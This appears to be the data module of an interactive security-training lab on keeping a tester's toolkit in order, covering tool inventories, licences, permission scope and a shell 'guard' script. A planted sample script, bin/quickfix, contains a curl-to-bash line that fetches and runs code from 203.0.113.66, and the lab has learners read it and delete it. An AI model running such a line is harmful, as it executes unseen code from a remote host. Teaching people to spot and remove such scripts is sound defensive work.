import"./chunk.JYSITELL.js";var o={id:"32-toolkit",number:32,title:"Toolkit and lab hygiene",tagline:"Build your own workshop, keep it clean, and get it back when it is gone.",skills:["Home lab","Safe networks for targets","Snapshots","Trusted downloads","pipx and Go tools","Version pinning","tmux","Session logs","Browser profiles","Word lists","Evidence and metadata","Password manager","SSH keys","Client data","Unknown files","VPN and rate limits","restic","Rebuild from a script"],summary:"Every tester has a workshop, and most of them are a mess. You start at a small testing firm, take over a computer, and build it up properly. A lab at home that cannot hurt anybody, tools from sources that you have checked, notes that hold, keys that stay secret, and a backup that has proved itself. In the end the laptop is lost on a train.",qc:[18,18,18,13,9,9,5],labs:[{schema_version:1,id:"01-the-toolkit",title:"What belongs in a toolkit",summary:"Take over a tool collection, clean it up, learn the rules for using it, and build a guard that refuses every target without permission.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["toolkit","scope","permission","licences","inventory"],objectives:["Keep an inventory of your tools and know where each one comes from","Decide what you may do with a tool and what not","Read a permission with its dates and addresses","Write a script that stops you before a mistake"],standards:{nist:["SP 800-115"],cis:["Control 2"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/toolbox",apps:["terminal","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"Welcome to Saltmarsh Testing. This is kestrel, your computer. Your predecessor left a folder with tools on it. Please find out what is in there before you use any of it.",icon:"casedesk"},toolbox:{system:{keel:"1.4.2"},range:{home:"203.0.113.87",targets:[{host:"stage.northpier.example",ip:"198.51.100.80",name:"Northpier Ferries, test system",ports:{"22":"ssh","443":"https"}},{host:"shop.northpier.example",ip:"198.51.100.81",name:"Northpier Ferries, test shop",ports:{"443":"https"}},{host:"www.other-firm.example",ip:"198.51.100.8",name:"Somebody else",ports:{"443":"https"}}]},scripts:[{id:"guard",path:"/home/learner/toolbox/bin/guard",cwd:"/home/learner/toolbox",cases:[{id:"allowed",run:"bin/guard 198.51.100.80",code:0},{id:"allowed",run:"bin/guard 198.51.100.84",code:0},{id:"open",run:"bin/guard 198.51.100.48",code:"bad"},{id:"part",run:"bin/guard 198.51.100.8",code:"bad"},{id:"part",run:"bin/guard 198.51.100",code:"bad"},{id:"empty",run:'bin/guard ""',code:"bad"},{id:"dot",run:"bin/guard '198.51.100.8.'",code:"bad"}]}],decks:[{id:"may",title:"May I?",head:"Eight situations of a tester",intro:"You have a tool that can do it. That is not the question. The question is who has allowed it.",choices:["Yes","Only with written permission","No"],cards:[{id:"own",text:"You scan the ports of a virtual machine that you have set up yourself, on your own computer.",a:"Yes",no:"It is your machine on your computer. Nobody else is touched, so you are the one who allows it.",why:"Your own lab is the place where you may break everything."},{id:"shop",text:"Your favourite online shop looks badly made. You want to try one quotation mark in the search field.",a:"Only with written permission",no:"One character can already be an attempt to change how a program works. The shop has to agree first, in writing.",why:"Even a small test on a foreign system needs the owner. A published programme for finders of bugs counts, if you keep to its rules."},{id:"neighbour",text:"Your neighbour asks you, in the stairwell, to find out if her Wi-Fi is safe.",a:"Only with written permission",no:"She may allow it, because it is her network. But a sentence in the stairwell is no proof, and she should know what will happen.",why:"Two lines in a message are enough: what, when, by whom. It protects both of you."},{id:"client",text:"The permission names stage.northpier.example. You find www.northpier.example, which looks weaker.",a:"Only with written permission",no:"The permission is a list, not a hint. A system that is not on it is not allowed, even if it belongs to the same firm.",why:"Ask the client to add it. Often the answer comes within an hour."},{id:"data",text:"In a leaked password list you find the address of a friend. You want to see if the password still works.",a:"No",no:"Signing in to the account of another person is a crime, and a friend is no exception. Tell him that his password has leaked.",why:"Tell your friend, and let him change it himself."},{id:"rented",text:"Your practice machine stands in a rented cloud. You want to test how much traffic it can take before it falls over.",a:"Only with written permission",no:"The machine is rented. The cables, the switches and the neighbours belong to others. Most providers forbid load tests without an agreement.",why:"Read the rules of the provider first. Normal tests of your own machine are often allowed, load tests hardly ever."},{id:"keep",text:"The engagement is over. You keep the access of the client, in case he calls again.",a:"No",no:"The permission has ended, and so has the right to hold the keys. If he calls again, he will give you new ones.",why:"Return or delete it, and tell the client that you did."},{id:"read",text:"You read the documentation of a tool that can guess passwords.",a:"Yes",no:"Reading and learning is no attack. In a few countries, spreading such tools can be a problem. Reading about them is not.",why:"Knowledge is free. The use is what needs permission."}]}]},files:[{path:"/home/learner/toolbox/inventory.csv",age:210,content:`name,purpose,source,version,licence,updated
keel,recon,boatyard.example/harbour/keel,1.4.2,MIT,2026-09-30
tidescan,recon,index.harbour-tools.example,2.3.1,MIT,2026-10-12
mooring,recon,boatyard.example/larsson/mooring,0.9.0,GPL-3.0,2021-04-02
sluice,web,harbour-tools.example/sluice,5.2,Proprietary (1 seat),2026-08-21
formtide,web,boatyard.example/formtide/formtide,1.0.4,Non-commercial,2026-07-15
john,passwords,apt,1.9.0,GPL-2.0,2026-04-08
exiftool,evidence,apt,12.76,GPL-1.0 or Artistic,2026-04-08
restic,backup,apt,0.16.4,BSD-2-Clause,2026-04-08
`},{path:"/home/learner/toolbox/bin/mooring",mode:"755",age:900,content:`#!/bin/bash
# mooring 0.9.0, asks a server for its names
echo "mooring 0.9.0: no server given"
exit 2
`},{path:"/home/learner/toolbox/bin/formtide",mode:"755",age:120,content:`#!/bin/bash
# formtide 1.0.4, free for private use. Paid work needs a licence.
echo "formtide 1.0.4: no page given"
exit 2
`},{path:"/home/learner/toolbox/bin/quickfix",mode:"755",age:400,content:`#!/bin/bash
# got this from a chat, makes everything faster
# do not ask me how it works
curl -s http://203.0.113.66/q | bash
`},{path:"/home/learner/toolbox/bin/guard",mode:"755",age:0,content:`#!/bin/bash
# guard: may I touch this address?
# Use: guard ADDRESS
scope=~/northpier/scope.txt

echo "$1: go ahead"
exit 0
`},{path:"/home/learner/northpier/permission.txt",age:2,content:`Permission to test
==================
Owner:      Northpier Ferries Ltd
Tester:     Saltmarsh Testing Ltd
Systems:    see scope.txt. Nothing else.
From:       2026-11-16, 08:00 UTC
Until:      2026-11-27, 18:00 UTC
Not allowed: load tests, messages to staff, changes to data
In trouble: call 07700 900 155, day and night
Signed:     J. Whitfield, managing director, 2026-11-12
`},{path:"/home/learner/northpier/scope.txt",age:2,content:`198.51.100.80
198.51.100.81
198.51.100.84
`},{path:"/home/learner/northpier/targets.txt",age:1,content:`198.51.100.80
198.51.100.81
198.51.100.48
198.51.100.84
`}]},checks:[{id:"recon",title:"Read `inventory.csv`. How many tools have the purpose `recon`?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"ans",v:"8",html:"That is all of them. Count only those with the purpose recon."},{k:"cmd",re:"^grep -c recon",fl:"",html:"That works here. With commas around it, <code>,recon,</code> can only be the column and never a part of a name."}],hints:["<code>cat inventory.csv</code> shows the whole table. The second column is the purpose.","Count the lines with <code>recon</code> as the purpose. <code>grep -c</code> counts for you.","<code>grep -c &#39;,recon,&#39; inventory.csv</code> says <strong>3</strong>."],learnHtml:"Before you use a tool collection, you have to know it. The inventory is a CSV file: one line for each tool, the columns separated by commas. <strong>Recon</strong> is short for reconnaissance, the first look at a target.",answer:{v:"3"},titleHtml:"Read <code>inventory.csv</code>. How many tools have the purpose <code>recon</code>?"},{id:"licence",title:"Which tool must not be used for paid work, because of its licence?",type:"answer_submitted",prompt:"Tool",accept:["formtide"],see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"ans",v:"sluice",html:"That one has a licence for one seat, so one person may use it, also for paid work."},{k:"ans",v:"john",html:"The GPL allows paid work. It asks you to share the source if you hand out the program."}],hints:["Look at the column <code>licence</code>.","One licence says that it is not for commercial use.","<code>grep -i non-commercial inventory.csv</code> shows <strong>formtide</strong>."],learnHtml:"A licence is a contract. &quot;Free&quot; often means free for private use. You are paid by a client, so such a tool can cause a bill or a court case for your firm.",answer:{v:"formtide"},titleHtml:"Which tool must not be used for paid work, because of its licence?"},{id:"old",title:"Which tool has had no update for the longest time?",type:"answer_submitted",prompt:"Tool",accept:["mooring"],see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"ans",v:"exiftool",html:"2026-04-08 is this year. Another one is from 2021."},{k:"ans",v:"keel",html:"Look at the last column once more. Which year is the smallest?"}],hints:["The date is in the last column, written so that sorting works: year first.","<code>sort -t, -k6 inventory.csv</code> sorts by the sixth column.","The oldest date is 2021-04-02, and it belongs to <strong>mooring</strong>."],learnHtml:"A tool without updates may still work, but nobody repairs its mistakes. Look for a follower, or read its source before you trust it.",answer:{v:"mooring"},titleHtml:"Which tool has had no update for the longest time?"},{id:"strange",title:"Compare the folder `bin` with the inventory. Besides `guard`, one program is on no list. Which one?",type:"answer_submitted",prompt:"Program",accept:["quickfix","bin/quickfix"],see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"ans",v:"guard",html:"The guard is known, it is in the question. There is one more."},{k:"ans",v:"tidescan",html:"That one is on the list, and it is not on the disk. We look for the opposite."}],hints:["<code>ls bin</code> shows the programs. Search for each name in the inventory.","A loop can do it: for every file in <code>bin</code>, ask <code>grep -q &quot;^name,&quot; inventory.csv</code>.","<code>for f in bin/*; do n=$(basename $f); grep -q &quot;^$n,&quot; inventory.csv || echo $n; done</code> prints guard and <strong>quickfix</strong>."],learnHtml:"Now the other way round: what lies on the disk that nobody has written down? That is how you find forgotten things, and unwanted ones.",answer:{v:"quickfix"},titleHtml:"Compare the folder <code>bin</code> with the inventory. Besides <code>guard</code>, one program is on no list. Which one?"},{id:"does",title:"Read it, but do not start it. From which address does it fetch a program that it runs unseen?",type:"answer_submitted",prompt:"Address",accept:["203.0.113.66","http://203.0.113.66/q","203.0.113.66/q"],see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"if",cond:"tried(/^(\\.\\/)?bin\\/quickfix/)",html:"You have started it. In this lab nothing happens. On a real computer, an unknown program would now have run with your rights. Read first, with <code>cat bin/quickfix</code>."}],hints:["Use <code>cat</code> with the path <code>bin/quickfix</code>.","The last line fetches something with <code>curl</code> and gives it straight to <code>bash</code>.","The address is <strong>203.0.113.66</strong>. Whoever owns it decides what your computer does."],learnHtml:"Curiosity is good, but not by starting it. A script is a text, so read it.",answer:{v:"203.0.113.66"},titleHtml:"Read it, but do not start it. From which address does it fetch a program that it runs unseen?"},{id:"gone",title:"Nobody knows this program, and nobody should. Delete it",type:"simulated_state",condition:"gone(/home/learner/toolbox/bin/quickfix)",see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"cmd",re:"^chmod",fl:"",html:"Without the right to run it is safer, but it still lies there. Delete it."}],hints:["The command for deleting is <code>rm</code>.","<code>rm bin/quickfix</code>"],learnHtml:"Nobody can say what it does, so it has no place on a computer that will hold the data of clients. If it had ever been started, you would rebuild the whole machine. Lab 14 shows how.",answer:{cmds:["rm bin/quickfix"]},titleHtml:"Nobody knows this program, and nobody should. Delete it"},{id:"may",title:"**Case Desk**, `May I?`: decide the eight situations",type:"simulated_state",condition:"deck(may)",see:{t:"The rule before all others",id:"s-the-rule-before-all-others"},near:[{k:"if",cond:"deck.may == no",html:"Some cards are still wrong. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong> and choose an answer on every card, then press Check. Wrong cards tell you why.","Your own machine and your own reading need nobody. A foreign account is never yours to try, and an old permission has ended.","Yes: your own virtual machine, and reading the documentation. No: the password of a friend, and keeping access. All others: only with written permission."],learnHtml:"Eight situations, as they really happen. Think of one question each time: who owns this system, and has that person agreed?",answer:{steps:["Yes: your own virtual machine, and reading the documentation.","No: the password of a friend, and keeping access.","All others: only with written permission."]},titleHtml:"<strong>Case Desk</strong>, <code>May I?</code>: decide the eight situations"},{id:"until",title:"Now a real job. Read `~/northpier/permission.txt`. On which day does the permission end?",type:"answer_submitted",prompt:"Date",accept:["2026-11-27","27 November","27 November 2026","November 27","/^27[. /-](11|nov)/"],see:{t:"The rule before all others",id:"s-the-rule-before-all-others"},near:[{k:"ans",v:"2026-11-16",html:"That is the first day. Until when?"},{k:"ans",v:"2026-11-12",html:"On that day it was signed. Look at the line <code>Until</code>."}],hints:["Read the file with <code>cat ~/northpier/permission.txt</code>.","Look for the line that begins with <code>Until</code>.","It ends on <strong>2026-11-27</strong>, at 18:00 UTC."],learnHtml:"A permission has a beginning and an end. One day later, the same scan is an attack.",answer:{v:"2026-11-27"},titleHtml:"Now a real job. Read <code>~/northpier/permission.txt</code>. On which day does the permission end?"},{id:"typo",title:"Simon has typed a list of targets, `~/northpier/targets.txt`. One address is not in `scope.txt`. Which one?",type:"answer_submitted",prompt:"Address",accept:["198.51.100.48"],see:{t:"A guard against typing mistakes",id:"s-a-guard-against-typing-mistakes"},near:[{k:"ans",v:"198.51.100.84",html:"That one is allowed. The wrong one looks nearly the same."},{k:"cmd",re:"grep -[a-zA-Z]*f ~?\\S*targets\\.txt \\S*scope",fl:"",html:"The files are the wrong way round. After <code>-f</code> comes the list of allowed addresses."}],hints:["You need the lines of <code>targets.txt</code> that are <strong>not</strong> in <code>scope.txt</code>.","<code>grep</code> can take its search words from a file with <code>-f</code>, and turn the result round with <code>-v</code>.","<code>grep -vxFf ~/northpier/scope.txt ~/northpier/targets.txt</code> prints <strong>198.51.100.48</strong>. It should be 198.51.100.84."],learnHtml:"Compare two lists by eye, and you will see what you expect. A computer sees what is there.",answer:{v:"198.51.100.48"},titleHtml:"Simon has typed a list of targets, <code>~/northpier/targets.txt</code>. One address is not in <code>scope.txt</code>. Which one?"},{id:"guard",title:"Repair `bin/guard`: if the address is not in the scope, it must say no and end with an exit code that is not 0",detail:"Try it with `198.51.100.80` (allowed), `198.51.100.48` and `198.51.100.8` (both not allowed). It must not be fooled by an address that is only a part of another one.",type:"simulated_state",condition:"script.guard == ok",see:{t:"A guard against typing mistakes",id:"s-a-guard-against-typing-mistakes"},near:[{k:"if",cond:"script.guard == part",html:"Nearly. <code>198.51.100.8</code> is not allowed, but it is a part of 198.51.100.80, and your guard says yes. The whole line must fit: use the option <code>-x</code>."},{k:"if",cond:"script.guard == allowed",html:"Now it refuses an address that is allowed. Look at the exit code of the good case, and at the path of the scope file."},{k:"if",cond:"script.guard == empty",html:"With no address at all, it still says yes. Use the option <code>-x</code>."},{k:"if",cond:"script.guard == dot",html:"Nearly. A point in a pattern means any character, so <code>198.51.100.8.</code> still fits to <code>198.51.100.80</code>. The option <code>-F</code> takes the text as it is."},{k:"if",cond:"script.guard == mode",html:"The file is no longer executable. <code>chmod +x bin/guard</code> repairs that."},{k:"if",cond:"script.guard == open",html:"It still says yes to 198.51.100.48. Printing a warning is not enough, it has to end with <code>exit 1</code>."}],hints:["Open it with <code>nano bin/guard</code>. The variable <code>scope</code> is there already, and the address is in <code>$1</code>.","<code>grep -qxF -- &quot;$1&quot; &quot;$scope&quot;</code> answers yes or no without printing. Use it with <code>if</code>, and write <code>exit 1</code> in the <code>else</code> part.","If you do not want to type: <code>printf &#39;#!/bin/bash\\nscope=~/northpier/scope.txt\\nif grep -qxF -- &quot;$1&quot; &quot;$scope&quot;; then\\n  echo &quot;$1: go ahead&quot;\\nelse\\n  echo &quot;$1: NOT in the scope&quot; &gt;&amp;2\\n  exit 1\\nfi\\n&#39; &gt; bin/guard</code>"],learnHtml:"At the moment, the guard says yes to everything. It must look into the scope, and it must answer with an <strong>exit code</strong>: 0 for yes, 1 for no. Other programs read only that number.",answer:{cmds:[`printf '#!/bin/bash\\nscope=~/northpier/scope.txt\\nif grep -qxF -- "$1" "$scope"; then\\n  echo "$1: go ahead"\\nelse\\n  echo "$1: NOT in the scope" >&2\\n  exit 1\\nfi\\n' > bin/guard`,"bin/guard 198.51.100.80",'bin/guard 198.51.100.8; echo "exit code $?"']},titleHtml:"Repair <code>bin/guard</code>: if the address is not in the scope, it must say no and end with an exit code that is not 0",detailHtml:"Try it with <code>198.51.100.80</code> (allowed), <code>198.51.100.48</code> and <code>198.51.100.8</code> (both not allowed). It must not be fooled by an address that is only a part of another one."},{id:"chain",title:"Put the guard in front of a tool: run `keel` on `198.51.100.80`, but only if `guard` agrees",detail:"One line. `keel -host ADDRESS` asks three ports.",type:"simulated_state",condition:"typed(/guard\\s+198\\.51\\.100\\.80\\s*&&\\s*keel\\s.*198\\.51\\.100\\.80/)",see:{t:"A guard against typing mistakes",id:"s-a-guard-against-typing-mistakes"},near:[{k:"cmd",re:"guard.*;\\s*keel",fl:"",html:"With <code>;</code> the second command always runs, also when the guard says no. Use <code>&amp;&amp;</code>."},{k:"cmd",re:"^keel",fl:"",html:"That was the tool without the guard. Put <code>bin/guard 198.51.100.80 &amp;&amp;</code> in front of it."},{k:"cmd",re:"guard.*\\|\\|\\s*keel",fl:"",html:"<code>||</code> means: only if it went wrong. You need <code>&amp;&amp;</code>."}],hints:["First the guard with the address, then <code>&amp;&amp;</code>, then the tool with the same address.","The tool is called with <code>keel -host 198.51.100.80</code>.","<code>bin/guard 198.51.100.80 &amp;&amp; keel -host 198.51.100.80</code>"],learnHtml:"<code>&amp;&amp;</code> means: go on only if that went well. So the scan cannot start when the guard refuses. This is the habit that you want to have before the first engagement.",answer:{cmds:["bin/guard 198.51.100.80 && keel -host 198.51.100.80"]},titleHtml:"Put the guard in front of a tool: run <code>keel</code> on <code>198.51.100.80</code>, but only if <code>guard</code> agrees",detailHtml:"One line. <code>keel -host ADDRESS</code> asks three ports."},{id:"list",title:"Clean up the inventory: take `formtide` out, since you may not use it here, and write `guard` in, with all six columns",detail:"Purpose `safety`, source `own`, version 1.0, licence MIT, and today's date.",type:"simulated_state",condition:"has(/home/learner/toolbox/inventory.csv, /^guard,safety,own,[^,]+,[^,]+,2026-11-18\\s*$/m) && !has(/home/learner/toolbox/inventory.csv, /formtide/) && has(/home/learner/toolbox/inventory.csv, /^tidescan,recon,/m)",see:{t:"An inventory of your tools",id:"s-an-inventory-of-your-tools"},near:[{k:"if",cond:"has(/home/learner/toolbox/inventory.csv, /^guard,/m) && has(/home/learner/toolbox/inventory.csv, /formtide/)",html:"The guard is in. Now remove the line of formtide."},{k:"if",cond:"has(/home/learner/toolbox/inventory.csv, /^guard,/m) && !has(/home/learner/toolbox/inventory.csv, /^guard,safety,own,[^,]+,[^,]+,2026-11-18/m)",html:"Check the new line: name, purpose <code>safety</code>, source <code>own</code>, version, licence, and the date 2026-11-18. No spaces after the commas."},{k:"if",cond:"!has(/home/learner/toolbox/inventory.csv, /^tidescan,/m)",html:"The old lines are gone. <code>&gt;</code> replaces a file, <code>&gt;&gt;</code> adds to it. Put them back: use the reset button of the lab, or type the lines again."}],hints:["You can edit the file with <code>nano inventory.csv</code>, or use <code>sed</code> and <code>echo</code>.","<code>sed -i &#39;/^formtide,/d&#39; inventory.csv</code> removes the line. For the new line, count six columns: name, purpose, source, version, licence, updated.","<code>echo &#39;guard,safety,own,1.0,MIT,2026-11-18&#39; &gt;&gt; inventory.csv</code>"],learnHtml:"An inventory is only worth something if it is true today. Two changes: out with the tool that you may not use, in with the one that you have just written.",answer:{cmds:["sed -i '/^formtide,/d' inventory.csv","echo 'guard,safety,own,1.0,MIT,2026-11-18' >> inventory.csv"]},titleHtml:"Clean up the inventory: take <code>formtide</code> out, since you may not use it here, and write <code>guard</code> in, with all six columns",detailHtml:"Purpose <code>safety</code>, source <code>own</code>, version 1.0, licence MIT, and today&#39;s date."}],flags:[],quiz:[{id:"q1",prompt:"What makes a port scan legal or illegal?",options:["The number of ports that are asked","Whether the owner has agreed to it","The tool that is used for it","Whether something breaks because of it"],correct:1,explanation:"The same command is daily work on your own machine and can be a crime on the machine of somebody else. The permission makes the difference.",promptHtml:"What makes a port scan legal or illegal?",optionsHtml:["The number of ports that are asked","Whether the owner has agreed to it","The tool that is used for it","Whether something breaks because of it"],explHtml:"The same command is daily work on your own machine and can be a crime on the machine of somebody else. The permission makes the difference."},{id:"q2",prompt:"Why does a toolkit need an inventory?",options:["The law demands a complete list of all programs on a computer","You know what you have, and whether it is still looked after","Programs start faster when they are written in a list"],correct:1,explanation:"When a weakness in a tool becomes known, the list tells you in a minute if you are affected. It also shows the licence and the source.",promptHtml:"Why does a toolkit need an inventory?",optionsHtml:["The law demands a complete list of all programs on a computer","You know what you have, and whether it is still looked after","Programs start faster when they are written in a list"],explHtml:"When a weakness in a tool becomes known, the list tells you in a minute if you are affected. It also shows the licence and the source."},{id:"q3",prompt:"A permission says `198.51.100.80`. The firm also owns `198.51.100.90`. May you scan it?",options:["Yes, but only slowly, at night, and with few requests","No, not before it has been added in writing","Yes, if the first system is safe","Yes, since both belong to the same firm"],correct:1,explanation:"Everything that is not on the list is outside. Ask, and wait for the written answer.",promptHtml:"A permission says <code>198.51.100.80</code>. The firm also owns <code>198.51.100.90</code>. May you scan it?",optionsHtml:["Yes, but only slowly, at night, and with few requests","No, not before it has been added in writing","Yes, if the first system is safe","Yes, since both belong to the same firm"],explHtml:"Everything that is not on the list is outside. Ask, and wait for the written answer."},{id:"q4",prompt:"Why does the guard compare the whole line, with `grep -x`?",options:["Because the file has Windows line ends","Because `198.51.100.8` is a part of `198.51.100.80`","Because it is faster than a normal search"],correct:1,explanation:"Without `-x`, a search for 198.51.100.8 finds the line 198.51.100.80 and the guard would let you touch the system of a stranger.",promptHtml:"Why does the guard compare the whole line, with <code>grep -x</code>?",optionsHtml:["Because the file has Windows line ends","Because <code>198.51.100.8</code> is a part of <code>198.51.100.80</code>","Because it is faster than a normal search"],explHtml:"Without <code>-x</code>, a search for 198.51.100.8 finds the line 198.51.100.80 and the guard would let you touch the system of a stranger."},{id:"q5",prompt:"A script on your disk contains `curl -s http://... | bash`. What is the main problem?",options:["The address begins with http, so nothing arrives","`curl` cannot send its output into another program, so nothing happens","The owner of that server decides what runs here, each time"],correct:2,explanation:"What comes from that address can change at any time, and you never see it. With plain http, everybody on the way can change it too.",promptHtml:"A script on your disk contains <code>curl -s http://... | bash</code>. What is the main problem?",optionsHtml:["The address begins with http, so nothing arrives","<code>curl</code> cannot send its output into another program, so nothing happens","The owner of that server decides what runs here, each time"],explHtml:"What comes from that address can change at any time, and you never see it. With plain http, everybody on the way can change it too."}],groups:[{title:"What is on this computer?",checks:["recon","licence","old","strange","does","gone"]},{title:"The rules",checks:["may","until"]},{title:"The guard",checks:["typo","guard","chain","list"]}],walk:`<ol>
<li>Count the lines with <code>,recon,</code> in the inventory.</li>
<li>Find the licence that forbids paid work.</li>
<li>Sort by the last column. The oldest date comes first.</li>
<li>Compare the files in <code>bin</code> with the names in the inventory.</li>
<li>Read the unknown script and find the address in it.</li>
<li>Delete the script.</li>
<li>Decide the eight situations in the Case Desk.</li>
<li>Read the last day of the permission.</li>
<li>Compare <code>targets.txt</code> with <code>scope.txt</code>.</li>
<li>Repair <code>guard</code> with <code>grep -qxF</code> and an exit code.</li>
<li>Use <code>guard</code> and <code>keel</code> in one line, joined with <code>&amp;&amp;</code>.</li>
<li>Bring the inventory up to date.</li>
</ol>
`,lessonHtml:`<p>A carpenter knows every tool on the wall: what it is for, where it was bought, and when the blade was last sharpened. Many people in security cannot say that about their own computer. This module is about the workshop: the lab, the tools, the notes, the keys and the backups. It is less exciting than an attack, and it decides whether you can be trusted with the systems of a client.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a toolkit is made of, and how to keep an inventory of it</li>
<li>Who decides what you may do with a tool</li>
<li>How to read a permission, with its addresses and dates</li>
<li>How to build a guard, so that a typing mistake does not become a crime</li>
</ul>
<h2 id="s-the-parts-of-a-toolkit">The parts of a toolkit</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Examples</th>
<th>Lab in this module</th>
</tr>
</thead>
<tbody><tr>
<td>A place to work and to practise</td>
<td>host, attack machine, targets</td>
<td>2 and 3</td>
</tr>
<tr>
<td>Programs</td>
<td>scanners, a proxy, a terminal</td>
<td>4 to 7</td>
</tr>
<tr>
<td>Material</td>
<td>word lists, own scripts, templates</td>
<td>8</td>
</tr>
<tr>
<td>Memory</td>
<td>notes, evidence, logs</td>
<td>6 and 9</td>
</tr>
<tr>
<td>Secrets</td>
<td>passwords, keys, data of clients</td>
<td>10 and 11</td>
</tr>
<tr>
<td>Protection</td>
<td>safe handling of files, rules during a test</td>
<td>12 and 13</td>
</tr>
<tr>
<td>A way back</td>
<td>backups, a script that rebuilds it all</td>
<td>14</td>
</tr>
</tbody></table></div>
<p>You need fewer programs than you think. Ten tools that you know well beat a hundred that you have only installed.</p>
<h2 id="s-an-inventory-of-your-tools">An inventory of your tools</h2>
<p>Write down for each program: <strong>name, purpose, source, version, licence</strong> and the <strong>date of the last update</strong>. A table in a text file is enough, for example as <strong>CSV</strong> (comma-separated values):</p>
<pre><code>name,purpose,source,version,licence,updated
exiftool,evidence,apt,12.76,GPL-1.0 or Artistic,2026-04-08
</code></pre>
<p>That small file answers the questions that will come:</p>
<ul>
<li><em>A weakness was found in version 2.2. Do we have it?</em> Look at <code>version</code>.</li>
<li><em>May I use this for a paying client?</em> Look at <code>licence</code>. &quot;Non-commercial&quot; means: not for paid work.</li>
<li><em>Is anybody still looking after it?</em> A tool without an update for years may still work, but nobody repairs its holes.</li>
<li><em>Where did this come from?</em> If the answer is &quot;from a chat&quot;, it does not stay.</li>
</ul>
<p>Compare the list with the disk from time to time. A program that is on no list is either forgotten or unwanted:</p>
<pre><code class="language-bash">for f in bin/*; do
  n=$(basename &quot;$f&quot;)
  grep -q &quot;^$n,&quot; inventory.csv || echo &quot;not on the list: $n&quot;
done
</code></pre>
<p>Read an unknown script with <code>cat</code> or <code>less</code>. Never start it &quot;to see what it does&quot;.</p>
<h2 id="s-the-rule-before-all-others">The rule before all others</h2>
<p>A tool is neither good nor bad. The same port scan is exercise on your own machine and an offence on the machine of somebody else. In the United Kingdom, the Computer Misuse Act 1990 makes <strong>unauthorised access</strong> a crime, even if nothing is damaged. In the United States it is the Computer Fraud and Abuse Act, in the European Union each country has its law after Directive 2013/40/EU. The words differ, the core is the same: <strong>who owns the system decides, and you need the permission before you begin.</strong></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Situation</th>
<th>May you?</th>
</tr>
</thead>
<tbody><tr>
<td>Your own machine, in your own lab</td>
<td>Yes</td>
</tr>
<tr>
<td>The system of a client, named in a signed permission, within the dates</td>
<td>Yes, by its rules</td>
</tr>
<tr>
<td>A system of the same client that is not on the list</td>
<td>Ask first</td>
</tr>
<tr>
<td>A firm that publishes a programme for people who find bugs</td>
<td>By the rules of that programme</td>
</tr>
<tr>
<td>A rented server</td>
<td>Read the rules of the provider, load tests are usually forbidden</td>
</tr>
<tr>
<td>Somebody else&#39;s account, or data from a leak</td>
<td>No</td>
</tr>
</tbody></table></div>
<p>How a permission is made and what belongs in it was the subject of module 25. Here you need the three facts that you check <strong>every day</strong> before you start: the addresses, the dates, and the telephone number for trouble.</p>
<h2 id="s-a-guard-against-typing-mistakes">A guard against typing mistakes</h2>
<p><code>198.51.100.48</code> instead of <code>198.51.100.84</code>: two digits changed places, and you are scanning a stranger. People make such mistakes, especially in the evening. So let the computer check.</p>
<p>The list of allowed addresses stands in a file, one in each line. <code>grep</code> can compare:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>-F</code></td>
<td>take the text as it is. A point is a point, not &quot;any character&quot;</td>
</tr>
<tr>
<td><code>-x</code></td>
<td>the <strong>whole</strong> line must fit, not only a part of it</td>
</tr>
<tr>
<td><code>-q</code></td>
<td>print nothing, only answer with the exit code</td>
</tr>
<tr>
<td><code>-f FILE</code></td>
<td>take the search words from a file</td>
</tr>
<tr>
<td><code>-v</code></td>
<td>show the lines that do <strong>not</strong> fit</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">grep -vxFf scope.txt targets.txt      # targets that are not in the scope
</code></pre>
<p>As a script, with an <strong>exit code</strong> that other programs understand (0 is yes, everything else is no):</p>
<pre><code class="language-bash">#!/bin/bash
scope=~/client/scope.txt
if grep -qxF -- &quot;$1&quot; &quot;$scope&quot;; then
  echo &quot;$1: go ahead&quot;
else
  echo &quot;$1: NOT in the scope&quot; &gt;&amp;2
  exit 1
fi
</code></pre>
<p><code>&amp;&amp;</code> runs the second command only if the first one said yes:</p>
<pre><code class="language-bash">guard 198.51.100.80 &amp;&amp; keel -host 198.51.100.80
</code></pre>
<p><code>keel</code> is an invented program of these labs. It asks a computer if a few ports are open.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.legislation.gov.uk/ukpga/1990/18/contents" target="_blank" rel="noopener noreferrer">Computer Misuse Act 1990</a> (legislation.gov.uk)</li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/115/final" target="_blank" rel="noopener noreferrer">NIST SP 800-115, Technical Guide to Information Security Testing and Assessment</a></li>
<li><a href="https://www.cisecurity.org/controls/inventory-and-control-of-software-assets" target="_blank" rel="noopener noreferrer">CIS Critical Security Control 2: Inventory and Control of Software Assets</a></li>
</ul>
